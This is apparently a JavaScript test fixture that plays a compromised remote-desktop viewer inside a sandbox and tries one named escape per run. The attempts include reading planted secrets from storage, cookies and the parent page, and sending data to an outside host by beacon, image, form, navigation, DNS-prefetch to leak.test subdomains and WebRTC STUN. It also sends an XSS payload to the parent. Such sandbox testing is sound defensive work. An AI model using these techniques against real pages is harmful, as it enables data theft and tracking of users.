// SPDX-License-Identifier: GPL-2.0-only
// In place of a viewer: a device that has taken over the drawing code. On the first click (so
// that nothing fails for want of one) it makes the attempt that the page names, and says how
// it went: {t: "tried", ok, why}. Some show only at the server (/hits).
"use strict";
conngScreen.ready.then(function (c) {
  var o = c.options, ws = new c.Socket("");
  ws.binaryType = "arraybuffer";
  function tried(ok, why) { c.say("tried", { ok: !!ok, why: String(why).slice(0, 200) }); }
  var later = function (ms) { return new Promise(function (r) { setTimeout(r, ms); }); };
  var link = function (rel, href) { var l = document.createElement("link"); l.rel = rel; l.href = href; document.head.appendChild(l); };
  async function rtc(Connection, stun) {
    var p = new Connection({ iceServers: [{ urls: "stun:" + (stun || o.stun) }] }), n = 0;
    p.onicecandidate = function (e) { if (e.candidate) n++; };
    p.createDataChannel("x");
    await p.setLocalDescription(await p.createOffer());
    await new Promise(function (r) { setTimeout(r, 2500); });
    return n > 0;
  }
  function name() { return "https://" + o.attempt + "-" + Math.random().toString(36).slice(2) + ".leak.test/"; }
  var attempts = {
    storage: function () { return localStorage.getItem("con-ng.key") === "SECRET"; },
    indexeddb: function () { return new Promise(function (ok, no) { var r = indexedDB.open("x"); r.onsuccess = function () { ok(true); }; r.onerror = no; }); },
    cookie: function () { return document.cookie.indexOf("SECRET") >= 0; },
    parent: function () { return parent.document.title === "page"; },
    fetch: async function () { return await (await fetch(o.inside + "/secret")).text() === "SECRET"; },
    fetchout: async function () { return (await fetch(o.outside + "/fetch")).ok; },
    beacon: async function () { navigator.sendBeacon(o.outside + "/beacon", "x"); await later(500); return "server"; },
    image: async function () { new Image().src = o.outside + "/image"; await later(500); return "server"; },
    script: async function () { var s = document.createElement("script"); s.src = o.outside + "/script"; document.head.appendChild(s); await later(500); return "server"; },
    preconnect: async function () { link("prefetch", o.outside + "/prefetch"); await later(500); return "server"; },
    websocket: async function () { new WebSocket(o.inside.replace("https", "wss") + "/ws"); await later(500); return "server"; },
    eval: function () { return (0, eval)("1+1") === 2; },
    wasm: function () { return new WebAssembly.Module(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])) instanceof WebAssembly.Module; },
    worker: function () { return new Promise(function (ok, no) { var w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = function () { ok(true); }; w.onerror = no; }); },
    window: async function () { var w = window.open(o.outside + "/window"); await later(800); return w ? "server" : false; },
    download: async function () { var a = document.createElement("a"); a.href = URL.createObjectURL(new Blob(["x"])); a.download = "taken.txt"; document.body.appendChild(a); a.click(); await later(1000); return "file"; },
    form: async function () { var f = document.createElement("form"); f.action = o.outside + "/form"; document.body.appendChild(f); f.submit(); await later(500); return "server"; },
    top: async function () { top.location = o.outside + "/top"; await later(500); return "server"; },
    self: async function () { location = o.outside + "/self"; await later(500); return "server"; },
    selfpage: async function () { location = o.inside + "/con-ng"; await later(500); return "server"; },
    selfframable: async function () { location = o.inside + "/framable"; await later(500); return "server"; },
    clipboard: async function () { await navigator.clipboard.writeText("x"); return true; },
    // the old way, which asks no permission: the text of a field, marked
    clipcopy: async function () {
      var f = document.createElement("textarea");
      f.value = "x";
      document.body.appendChild(f);
      f.select();
      return document.execCommand("copy");
    },
    clipread: async function () { return (await navigator.clipboard.readText()).length >= 0; },
    fullscreen: async function () { await document.documentElement.requestFullscreen(); return !!document.fullscreenElement; },
    webrtc: function () { return rtc(window.RTCPeerConnection || parent.RTCPeerConnection); },
    // the same out of a window of its own making, which has all names anew
    webrtcframe: async function () {
      var f = document.createElement("iframe");
      document.body.appendChild(f);
      return rtc(f.contentWindow.RTCPeerConnection);
    },
    webrtcdoc: async function () {
      var f = document.createElement("iframe");
      f.srcdoc = "<script>(" + rtc + ")(RTCPeerConnection, " + JSON.stringify(o.stun) + ")</" + "script>";
      document.body.appendChild(f);
      await later(3000);
      return "server";
    },
    dns: async function () { link("dns-prefetch", name()); await later(1500); return "server"; },
    // the same by a connection, which has to look the name up first
    dnspreconnect: async function () { link("preconnect", name()); await later(1500); return "server"; },
    // and by HTML text, by a page of its own inside, by going there, and by a link to be clicked
    dnshtml: async function () { document.body.insertAdjacentHTML("beforeend", '<link rel="preconnect" href="' + name() + '">'); await later(1500); return "server"; },
    dnssrcdoc: async function () { var f = document.createElement("iframe"); f.srcdoc = '<link rel="preconnect" href="' + name() + '">'; document.body.appendChild(f); await later(1500); return "server"; },
    dnsframe: async function () { var f = document.createElement("iframe"); f.src = name(); document.body.appendChild(f); await later(1500); return "server"; },
    dnsself: async function () { location = name(); await later(1500); return "server"; },
    dnsrefresh: async function () { document.head.insertAdjacentHTML("beforeend", '<meta http-equiv="refresh" content="0;url=' + name() + '">'); await later(1500); return "server"; },
    dnsclick: async function () {
      var a = document.createElement("a");
      a.href = name();
      a.style.cssText = "position:fixed;inset:0;display:block";
      document.body.appendChild(a);
      await later(4000);
      return "server";
    },
    dnsfetch: async function () { fetch(name()).catch(function () {}); await later(1500); return "server"; },
    // what a viewer does: bytes both ways, and a Blob among them
    echo: function () {
      return new Promise(function (ok) {
        ws.onmessage = function (e) { ok(new Uint8Array(e.data).join() === "5,6"); };
        ws.send(new Uint8Array([1]));
        ws.send(new Blob([new Uint8Array([2])]));
        ws.send(new Uint8Array([3]).buffer);
      });
    },
    // what the page may be sent
    say: async function () {
      ["ready", "<b>", 5, "login"].forEach(function (w) { c.say(w, "<img src=x onerror=alert(1)>"); });
      [[800, 600], [0, 600], [1e6, 600], ["800", 600]].forEach(function (s) { c.say("size", { w: s[0], h: s[1] }); });
      c.say("failed", "x".repeat(1e6));
      return true;
    }
  };
  addEventListener("click", function () {
    Promise.resolve().then(attempts[o.attempt]).then(function (r) { tried(r === true || typeof r === "string", r); }, function (e) { tried(false, e && (e.name || e.type) || e); });
  }, { once: true });
  c.say("ready");
});
